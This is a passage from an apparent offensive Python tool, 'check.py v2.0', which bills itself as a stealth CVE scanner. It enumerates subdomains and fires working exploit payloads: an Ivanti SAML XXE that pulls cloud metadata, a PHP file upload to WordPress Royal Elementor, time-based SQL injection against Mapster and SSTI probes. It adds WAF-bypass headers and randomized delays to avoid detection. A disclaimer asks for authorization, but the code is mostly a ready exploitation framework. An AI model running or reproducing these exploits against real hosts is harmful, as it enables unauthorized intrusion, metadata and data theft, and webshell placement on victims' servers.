            "Jenkins agent-to-controller file read - version potentially vulnerable", url, f"version:{version}", False)

    # ═══════════════════════════════════════════════════════════════════
    #  IVANTI SSRF
    # ═══════════════════════════════════════════════════════════════════

    def cve_2024_21893(self, url, host_info, bypass_h):
        """CVE-2024-21893 Ivanti Connect Secure SSRF via SAML XXE (unauth)"""
        cve = "CVE-2024-21893"
        body = host_info.get("body", "")
        if not any(x in body for x in ["Ivanti", "Pulse Secure", "ivanti"]):
            return None
        ssrf_target = "http://169.254.169.254/latest/meta-data/"
        saml = (
            '<?xml version="1.0" encoding="UTF-8"?>'
            f'<!DOCTYPE foo [<!ENTITY xxe SYSTEM "{ssrf_target}">]>'
            '<samlp:AuthnRequest xmlns:samlp="urn:oasis:names:tc:SAML:2.0:protocol">'
            '<saml:Issuer xmlns:saml="urn:oasis:names:tc:SAML:2.0:assertion">&xxe;</saml:Issuer>'
            '</samlp:AuthnRequest>'
        )
        r = self.s.post(f"{url}/dana-ws/saml20.ws", data=saml,
            headers={**bypass_h, "Content-Type": "text/xml"})
        if r and r.status_code == 200 and "ami-id" in r.text:
            return make_finding(cve, "HIGH", "ivanti",
                "Ivanti SSRF via SAML XXE - AWS metadata leaked", url, r.text[:200], True)
        if r and r.status_code in [200, 500]:
            return make_finding(cve, "HIGH", "ivanti",
                "Ivanti SAML endpoint accessible - SSRF/XXE possible", url, f"status:{r.status_code}", False)
        return None

    # ═══════════════════════════════════════════════════════════════════
    #  ADDITIONAL WORDPRESS PLUGINS
    # ═══════════════════════════════════════════════════════════════════

    def cve_2022_1329(self, url, host_info, bypass_h):
        """CVE-2022-1329 Elementor Website Builder RCE (3.6.0-3.6.2)"""
        cve = "CVE-2022-1329"
        r = self.s.get(f"{url}/wp-content/plugins/elementor/readme.txt", headers=bypass_h)
        if not r or r.status_code == 404:
            return None
        mv = re.search(r'Stable tag:\s*([0-9.]+)', r.text)
        if mv and version_lte(mv.group(1), "3.6.2") and not version_lte(mv.group(1), "3.5.99"):
            r2 = self.s.post(f"{url}/wp-admin/admin-ajax.php",
                data={"action": "elementor_ajax",
                      "actions": '{"get_templates_data":{"type":"upload"}}',
                      "_nonce": "invalid", "editor_post_id": "1"},
                headers={**bypass_h, "Content-Type": "application/x-www-form-urlencoded"})
            if r2 and r2.status_code == 200 and "nonce" not in r2.text.lower():
                return make_finding(cve, "CRITICAL", "wordpress",
                    "Elementor RCE 3.6.x - import endpoint unauth accessible",
                    url, f"version:{mv.group(1)}", False)
        return None

    def cve_2023_5360(self, url, host_info, bypass_h):
        """CVE-2023-5360 Royal Elementor Addons Unrestricted File Upload (unauth)"""
        cve = "CVE-2023-5360"
        r = self.s.get(f"{url}/wp-content/plugins/royal-elementor-addons/", headers=bypass_h)
        if not r or r.status_code == 404:
            return None
        c = canary()
        php_shell = f"<?php echo '{c}'; ?>".encode()
        r2 = self.s.post(f"{url}/wp-admin/admin-ajax.php",
            files={"file": (f"{c}.php", php_shell, "image/jpeg")},
            data={"action": "wpr_addons_upload_file", "type": "image"},
            headers=bypass_h)
        if r2 and r2.status_code == 200:
            try:
                furl = r2.json().get("url") or r2.json().get("file_url")
                if furl:
                    r3 = self.s.get(furl, headers=bypass_h)
                    if r3 and c in r3.text:
                        return make_finding(cve, "CRITICAL", "wordpress",
                            "Royal Elementor File Upload RCE - PHP shell executed", url, f"shell:{furl}", True)
            except Exception:
                pass
            return make_finding(cve, "CRITICAL", "wordpress",
                "Royal Elementor File Upload - endpoint accepts PHP files", url, f"status:{r2.status_code}", False)
        return None

    def cve_2024_10592(self, url, host_info, bypass_h):
        """CVE-2024-10592 Mapster WP Maps SQLi (unauth time-based)"""
        cve = "CVE-2024-10592"
        r = self.s.get(f"{url}/wp-content/plugins/mapster-wp-maps/", headers=bypass_h)
        if not r or r.status_code == 404:
            return None
        start = time.time()
        self.s.post(f"{url}/wp-admin/admin-ajax.php",
            data={"action": "mapster_wp_maps_get_single_map", "id": "1 AND SLEEP(3)-- -"},
            headers={**bypass_h, "Content-Type": "application/x-www-form-urlencoded"})
        elapsed = time.time() - start
        if elapsed >= 2.8:
            return make_finding(cve, "HIGH", "wordpress",
                "Mapster WP Maps SQLi - time-based blind (3s delay)", url, f"delay:{elapsed:.1f}s", True)
        return None

    def cve_2024_7954(self, url, host_info, bypass_h):
        """CVE-2024-7954 SSTI detection (Twig/Smarty/Jinja2 in web params)"""
        cve = "CVE-2024-7954"
        ssti_tests = [("{{7*7}}", "49"), ("${7*7}", "49"), ("{7*7}", "49")]
        for path in ["/", "/search", "/api/v1/search"]:
            for payload, expected in ssti_tests:
                r = self.s.get(f"{url}{path}",
                    params={"q": payload, "search": payload, "s": payload}, headers=bypass_h)
                if r and r.status_code == 200 and expected in r.text and payload not in r.text:
                    return make_finding(cve, "HIGH", "ssti",
                        "SSTI - template expression evaluated", url, f"payload:{payload} path:{path}", True)
        return None

# =============================================================================
#  CLASS: FalsePositiveValidator
# =============================================================================
class FalsePositiveValidator:
    """Validasi finding untuk mengurangi false positive"""

    def __init__(self, session: StealthSession):
        self.s = session

    def revalidate(self, finding: Dict, url: str, bypass_h: Dict) -> Dict:
        """Re-run exploit untuk konfirmasi"""
        finding = dict(finding)
        finding["revalidated"] = False

        cve = finding.get("cve", "")
        evidence = finding.get("evidence", "")

        # Skip jika sudah validated
        if finding.get("validated"):
            finding["revalidated"] = True
            return finding

        # Untuk findings yang belum validated, cek apakah evidence masih ada
        if "status:" in evidence:
            # Extract the path and re-check
            m = re.search(r'path:([^\s]+)', evidence)
            if m:
                path = m.group(1)
                r = self.s.raw_get(f"{url}{path}")
                if r and r.status_code in [200, 301, 302]:
                    finding["revalidated"] = True

        return finding

    def baseline_diff(self, url: str, path: str, test_response) -> bool:
        """Check apakah response berbeda dari baseline"""
        if not test_response:
            return False
        baseline = self.s.raw_get(f"{url}{path}")
        if not baseline:
            return True  # Assume different if baseline fails
        if baseline.status_code != test_response.status_code:
            return True
        if abs(len(baseline.text) - len(test_response.text)) > 100:
            return True
        return False


# =============================================================================
#  CLASS: Reporter
# =============================================================================
class Reporter:
    """Output laporan ke terminal dan file JSON"""

    SEV_COLORS = {
        "CRITICAL": RED + BOLD,
        "HIGH"    : YELLOW + BOLD,
        "MEDIUM"  : CYAN,
        "LOW"     : WHITE,
    }

    def print_finding(self, f: Dict):
        sev = f.get("severity", "?")
        cve = f.get("cve", "?")
        desc = f.get("desc", "")
        host = f.get("host", "")
        val  = "✓ VULNERABLE" if f.get("validated") else "~ UNCONFIRMED"
        c = self.SEV_COLORS.get(sev, WHITE)
        print(f"\n{c}{'='*60}{RESET}")
        print(f"{c}[{val}] {cve} [{sev}]{RESET}")
        print(f"  Host    : {host}")
        print(f"  Desc    : {desc}")
        print(f"  Evidence: {f.get('evidence','')[:200]}")
        print(f"{c}{'='*60}{RESET}")

    def print_banner(self, domain: str, total_subs: int, live: int):
        print(BANNER)
        print(f"  {'═'*50}")
        print(f"  Target     : {CYAN}{domain}{RESET}")
        print(f"  Subdomains : {total_subs}")
        print(f"  Live hosts : {live}")
        print(f"  Mode       : {YELLOW}STEALTH{RESET} (delay {STEALTH['min_delay']}-{STEALTH['max_delay']}s)")
        print(f"  {'═'*50}\n")

    def print_summary(self, findings: List[Dict]):
        vulnerable   = [f for f in findings if f.get("validated")]
        unconfirmed  = [f for f in findings if not f.get("validated")]

        print(f"\n{'═'*60}")
        print(f"  SCAN COMPLETE")
        print(f"{'═'*60}")
        print(f"  {GREEN}VULNERABLE   : {len(vulnerable)}{RESET}")
        print(f"  {YELLOW}UNCONFIRMED  : {len(unconfirmed)}{RESET}")
        print(f"  TOTAL FOUND  : {len(findings)}")
        print(f"{'═'*60}")

        if vulnerable:
            print(f"\n{RED}{BOLD}[!] VULNERABLE FINDINGS:{RESET}")
            for f in vulnerable:
                print(f"  {RED}[VULN]{RESET} {f['cve']} [{f['severity']}] → {f['host']}")
        if unconfirmed:
            print(f"\n{YELLOW}[~] UNCONFIRMED FINDINGS:{RESET}")
            for f in unconfirmed:
                print(f"  {YELLOW}[UNCT]{RESET} {f['cve']} [{f['severity']}] → {f['host']}")

    def save_json(self, findings: List[Dict], domain: str, output: Optional[str]):
        if not output:
            ts = datetime.now().strftime("%Y%m%d_%H%M%S")
            output = f"report_{domain.replace('.','_')}_{ts}.json"
        report = {
            "tool"     : "check.py v2.0",
            "domain"   : domain,
            "timestamp": datetime.now().isoformat(),
            "total"    : len(findings),
            "vulnerable": len([f for f in findings if f.get("validated")]),
            "findings" : findings,
        }
        with open(output, "w") as fp:
            json.dump(report, fp, indent=2)
        cprint(f"\n[+] Report saved: {output}", "green", bold=True)
        return output

    def list_cves(self):
        """Tampilkan semua CVE yang di-support"""
        print(BANNER)
        scanner = CVEScanner(None, None)
        methods = [m for m in dir(scanner) if m.startswith("cve_")]
        cves = [m.replace("cve_", "CVE-").replace("_", "-", 3) for m in methods]
        print(f"  Total CVEs: {len(cves)}\n")
        for i, cve in enumerate(sorted(cves), 1):
            print(f"  {i:3d}. {cve}")


# =============================================================================
#  MAIN
# =============================================================================
def main():
    parser = argparse.ArgumentParser(
        description="check.py v2.0 — CVE Scanner with Stealth Mode | 200 CVEs | Authorized Use Only",
        formatter_class=argparse.RawTextHelpFormatter,
    )
    parser.add_argument("-d", "--domain",    help="Target domain (e.g. example.com)")
    parser.add_argument("--confirm",         action="store_true",
                        help="Confirm you have authorization to scan this target")
    parser.add_argument("--timeout",         type=int, default=15, help="Request timeout (default: 15)")
    parser.add_argument("--delay-min",       type=float, default=1.5, help="Min delay between requests (default: 1.5)")
    parser.add_argument("--delay-max",       type=float, default=5.0, help="Max delay between requests (default: 5.0)")
    parser.add_argument("--output", "-o",    help="Output JSON file (default: auto-named)")
    parser.add_argument("--skip-subdomain",  action="store_true",
                        help="Skip subdomain enumeration, scan domain directly")
    parser.add_argument("--cve",             help="Comma-separated CVE IDs to run (e.g. CVE-2024-4577,CVE-2024-23897)")
    parser.add_argument("--list-cve",        action="store_true", help="List all supported CVEs")
    parser.add_argument("--workers",         type=int, default=3, help="Max concurrent workers (default: 3)")

    args = parser.parse_args()

    reporter = Reporter()

    # List CVEs
    if args.list_cve:
        reporter.list_cves()
        sys.exit(0)

    if not args.domain:
        parser.print_help()
        sys.exit(1)

    # Legal confirmation
    if not args.confirm:
        print(BANNER)
        print(f"""
{RED}╔══════════════════════════════════════════════════════════╗
║  LEGAL DISCLAIMER — READ BEFORE RUNNING                  ║
║                                                          ║
║  This tool performs active exploitation attempts.        ║
║  Use ONLY on systems you own or have EXPLICIT WRITTEN    ║
║  permission to test.                                     ║
║                                                          ║
║  Run with --confirm to acknowledge and proceed.          ║
╚══════════════════════════════════════════════════════════╝{RESET}
""")
        sys.exit(1)

    # Apply config overrides
    STEALTH["min_delay"]   = args.delay_min
    STEALTH["max_delay"]   = args.delay_max
    STEALTH["timeout"]     = args.timeout
    STEALTH["max_workers"] = args.workers

    # Init components
    session   = StealthSession(timeout=args.timeout)
    waf_det   = WAFDetector()
    fp_val    = FalsePositiveValidator(session)
    scanner   = CVEScanner(session, waf_det)
    enum      = SubdomainEnumerator(session)
    checker   = LiveHostChecker(session, timeout=args.timeout)
    fprint    = Fingerprinter(session)

    domain    = args.domain.strip().lower().replace("https://","").replace("http://","").split("/")[0]
    all_findings: List[Dict] = []

    print(BANNER)
    cprint(f"[*] Target: {domain}", "cyan", bold=True)
    cprint(f"[*] Mode: STEALTH (delay {args.delay_min}-{args.delay_max}s, workers:{args.workers})", "yellow")
    cprint(f"[*] Authorized use only. All activity logged.\n", "yellow")

    # Step 1: Subdomain enumeration
    if args.skip_subdomain:
        subdomains = [domain]
        cprint(f"[*] Skipping subdomain enum — scanning {domain} directly", "cyan")
    else:
        cprint(f"\n[*] PHASE 1: Subdomain Enumeration", "cyan", bold=True)
        subdomains = enum.enumerate(domain)
        cprint(f"\n[+] Total unique subdomains: {len(subdomains)}", "green", bold=True)

    # Step 2: Live host detection
    cprint(f"\n[*] PHASE 2: Live Host Detection", "cyan", bold=True)
    live_hosts = checker.check_all(subdomains)
    cprint(f"\n[+] Live hosts: {len(live_hosts)}", "green", bold=True)

    if not live_hosts:
        cprint("[-] No live hosts found. Exiting.", "red")
        sys.exit(0)

    reporter.print_banner(domain, len(subdomains), len(live_hosts))

    # Step 3: Fingerprint + CVE scan per host
    cprint(f"\n[*] PHASE 3: Fingerprinting + CVE Scan", "cyan", bold=True)

    filter_cves = None
    if args.cve:
        filter_cves = [c.strip().upper() for c in args.cve.split(",")]

    for host_info in live_hosts:
        url = host_info["url"]
        cprint(f"\n[>] Scanning: {url}", "blue", bold=True)

        # Fingerprint
        tech_stack = fprint.fingerprint_all(host_info)
        if tech_stack:
            techs_str = ", ".join(f"{k}({v.get('version','?')})" for k, v in tech_stack.items())
            cprint(f"  [~] Tech: {techs_str}", "magenta")
        else:
            cprint(f"  [~] Tech: unknown (running all checks)", "magenta")

        # WAF
        waf_type = waf_det.detect(host_info)
        if waf_type:
            cprint(f"  [!] WAF: {waf_type.upper()}", "yellow")

        # Run CVE scanner
        try:
            findings = scanner.run(host_info, tech_stack)
        except Exception as e:
            cprint(f"  [-] Scanner error: {e}", "red")
            findings = []

        # Filter specific CVEs if requested
        if filter_cves:
            findings = [f for f in findings if f.get("cve") in filter_cves]

        if findings:
            for f in findings:
                reporter.print_finding(f)
            all_findings.extend(findings)
        else:
            cprint(f"  [-] No vulnerabilities found on {url}", "white")

    # Step 4: Summary + Report
    reporter.print_summary(all_findings)

    if all_findings:
        reporter.save_json(all_findings, domain, args.output)
    else:
        cprint("\n[-] No findings to save.", "white")

    cprint(f"\n[*] Scan complete. Stay legal. 🛡️\n", "cyan", bold=True)


if __name__ == "__main__":
    main()
